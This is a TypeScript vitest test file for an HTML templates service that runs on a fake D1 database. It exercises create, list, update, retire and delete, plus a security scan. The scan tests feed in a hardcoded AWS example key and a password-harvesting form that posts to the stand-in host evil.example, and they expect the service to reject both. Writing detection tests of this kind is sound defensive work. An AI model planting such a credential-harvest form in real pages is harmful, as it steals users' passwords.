import { describe, expect, it } from 'vitest';
import type { D1Database } from '@cloudflare/workers-types';
import {
  createTemplate,
  deleteTemplate,
  getTemplate,
  listTemplates,
  retireTemplate,
  updateTemplate,
} from './templates-service';

interface StoredTemplate {
  id: string;
  slug: string;
  name: string;
  category: string | null;
  kind: string;
  html: string;
  fields_json: string;
  version: number;
  state: string;
  created_at: string | null;
  updated_at: string | null;
}

/**
 * Minimal D1-shaped fake supporting the queries the templates service issues:
 * the slug-existence SELECT, the full-row SELECT (get), the list SELECT, and
 * the INSERT/UPDATE/DELETE writes. Filtering for list is approximated by
 * sniffing the WHERE-clause binds.
 */
function fakeDb(seed: StoredTemplate[] = []) {
  const rows = new Map<string, StoredTemplate>(seed.map((r) => [r.slug, { ...r }]));

  const db = {
    rows,
    prepare(sql: string) {
      const stmt = {
        _args: [] as unknown[],
        bind(...args: unknown[]) {
          stmt._args = args;
          return stmt;
        },
        async first<T>(): Promise<T | null> {
          if (sql.includes('SELECT id FROM artefact_templates WHERE slug')) {
            const slug = stmt._args[0] as string;
            const row = rows.get(slug);
            return (row ? { id: row.id } : null) as T | null;
          }
          if (sql.includes('FROM artefact_templates WHERE slug')) {
            const slug = stmt._args[0] as string;
            return (rows.get(slug) ?? null) as T | null;
          }
          return null;
        },
        async all<T>(): Promise<{ results: T[] }> {
          // list: optional category/state filters supplied as binds in order.
          let out = [...rows.values()];
          if (sql.includes('category = ?')) {
            const cat = stmt._args[0] as string;
            out = out.filter((r) => r.category === cat);
          }
          if (sql.includes('state = ?')) {
            // state bind is last when both present, else first.
            const stateBind = stmt._args[stmt._args.length - 1] as string;
            out = out.filter((r) => r.state === stateBind);
          }
          return { results: out as T[] };
        },
        async run() {
          if (sql.startsWith('INSERT INTO artefact_templates')) {
            const [id, slug, name, category, kind, html, fields_json] = stmt._args as [
              string, string, string, string | null, string, string, string,
            ];
            const now = '2026-06-17T00:00:00.000Z';
            rows.set(slug, {
              id, slug, name, category, kind, html, fields_json,
              version: 1, state: 'draft', created_at: now, updated_at: now,
            });
          } else if (sql.includes("SET state = 'retired'")) {
            const slug = stmt._args[stmt._args.length - 1] as string;
            const row = rows.get(slug);
            if (row) { row.state = 'retired'; row.version += 1; row.updated_at = stmt._args[0] as string; }
          } else if (sql.startsWith('UPDATE artefact_templates')) {
            const slug = stmt._args[stmt._args.length - 1] as string;
            const row = rows.get(slug);
            if (row) {
              const [name, category, kind, html, fields_json, state] = stmt._args as [
                string, string | null, string, string, string, string,
              ];
              row.name = name; row.category = category; row.kind = kind;
              row.html = html; row.fields_json = fields_json; row.state = state;
              row.version += 1;
              row.updated_at = stmt._args[stmt._args.length - 2] as string;
            }
          } else if (sql.startsWith('DELETE FROM artefact_templates')) {
            const slug = stmt._args[0] as string;
            rows.delete(slug);
          }
          return { success: true };
        },
      };
      return stmt;
    },
  };
  return db as unknown as D1Database & { rows: Map<string, StoredTemplate> };
}

const SAFE_HTML = '<!doctype html><main><h1>{{name}}</h1><p>{{message}}</p></main>';

describe('templates-service create/get/list', () => {
  it('creates a draft template at version 1 and reads it back', async () => {
    const db = fakeDb();
    const res = await createTemplate({
      db,
      slug: 'birthday-card',
      name: 'Birthday Card',
      category: 'cards',
      kind: 'card',
      html: SAFE_HTML,
      fields: [{ name: 'name', label: 'Name', type: 'text', required: true }],
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.template.version).toBe(1);
    expect(res.template.state).toBe('draft');
    expect(res.template.fields).toHaveLength(1);

    const got = await getTemplate({ db, slug: 'birthday-card' });
    expect(got?.name).toBe('Birthday Card');
    expect(got?.fields[0]).toMatchObject({ name: 'name', required: true });
  });

  it('rejects a duplicate slug with 409', async () => {
    const db = fakeDb();
    await createTemplate({ db, slug: 'dup', name: 'One', html: SAFE_HTML });
    const res = await createTemplate({ db, slug: 'dup', name: 'Two', html: SAFE_HTML });
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.status).toBe(409);
  });

  it('lists templates filtered by category and state', async () => {
    const db = fakeDb();
    await createTemplate({ db, slug: 'a', name: 'A', category: 'cards', html: SAFE_HTML });
    await createTemplate({ db, slug: 'b', name: 'B', category: 'invites', html: SAFE_HTML });
    const cards = await listTemplates({ db, category: 'cards' });
    expect(cards).toHaveLength(1);
    expect(cards[0].slug).toBe('a');
    const drafts = await listTemplates({ db, state: 'draft' });
    expect(drafts).toHaveLength(2);
    const published = await listTemplates({ db, state: 'published' });
    expect(published).toHaveLength(0);
  });
});

describe('templates-service update/retire/delete', () => {
  it('update bumps version and persists changes', async () => {
    const db = fakeDb();
    await createTemplate({ db, slug: 'card', name: 'Card', html: SAFE_HTML });
    const res = await updateTemplate({ db, slug: 'card', name: 'Renamed', state: 'published' });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.template.version).toBe(2);
    expect(res.template.name).toBe('Renamed');
    expect(res.template.state).toBe('published');
  });

  it('update 404s an unknown slug', async () => {
    const db = fakeDb();
    const res = await updateTemplate({ db, slug: 'nope', name: 'x' });
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.status).toBe(404);
  });

  it('retire sets state=retired', async () => {
    const db = fakeDb();
    await createTemplate({ db, slug: 'card', name: 'Card', html: SAFE_HTML });
    const res = await retireTemplate({ db, slug: 'card' });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.template.state).toBe('retired');
  });

  it('delete removes the row', async () => {
    const db = fakeDb();
    await createTemplate({ db, slug: 'card', name: 'Card', html: SAFE_HTML });
    const res = await deleteTemplate({ db, slug: 'card' });
    expect(res.ok).toBe(true);
    expect(await getTemplate({ db, slug: 'card' })).toBeNull();
  });
});

describe('templates-service security scan', () => {
  it('rejects a template containing a hardcoded AWS secret', async () => {
    const db = fakeDb();
    const res = await createTemplate({
      db,
      slug: 'leaky',
      name: 'Leaky',
      html: `<!doctype html><script>const k = "AKIAIOSFODNN7EXAMPLE";</script>`,
    });
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.status).toBe(422);
    expect(res.error).toBe('template_unsafe');
    // Nothing was written.
    expect(await getTemplate({ db, slug: 'leaky' })).toBeNull();
  });

  it('rejects a credential-harvest form posting to an external origin', async () => {
    const db = fakeDb();
    const res = await createTemplate({
      db,
      slug: 'phish',
      name: 'Phish',
      html: `<!doctype html><form action="https://evil.example/collect" method="post">
        <input type="password" name="pw"></form>`,
    });
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.status).toBe(422);
  });

  it('blocks editing a safe template into a malicious one', async () => {
    const db = fakeDb();
    await createTemplate({ db, slug: 'card', name: 'Card', html: SAFE_HTML });
    const res = await updateTemplate({
      db,
      slug: 'card',
      html: `<!doctype html><script>const k = "AKIAIOSFODNN7EXAMPLE";</script>`,
    });
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.status).toBe(422);
    // Original HTML preserved.
    const got = await getTemplate({ db, slug: 'card' });
    expect(got?.html).toBe(SAFE_HTML);
    expect(got?.version).toBe(1);
  });
});
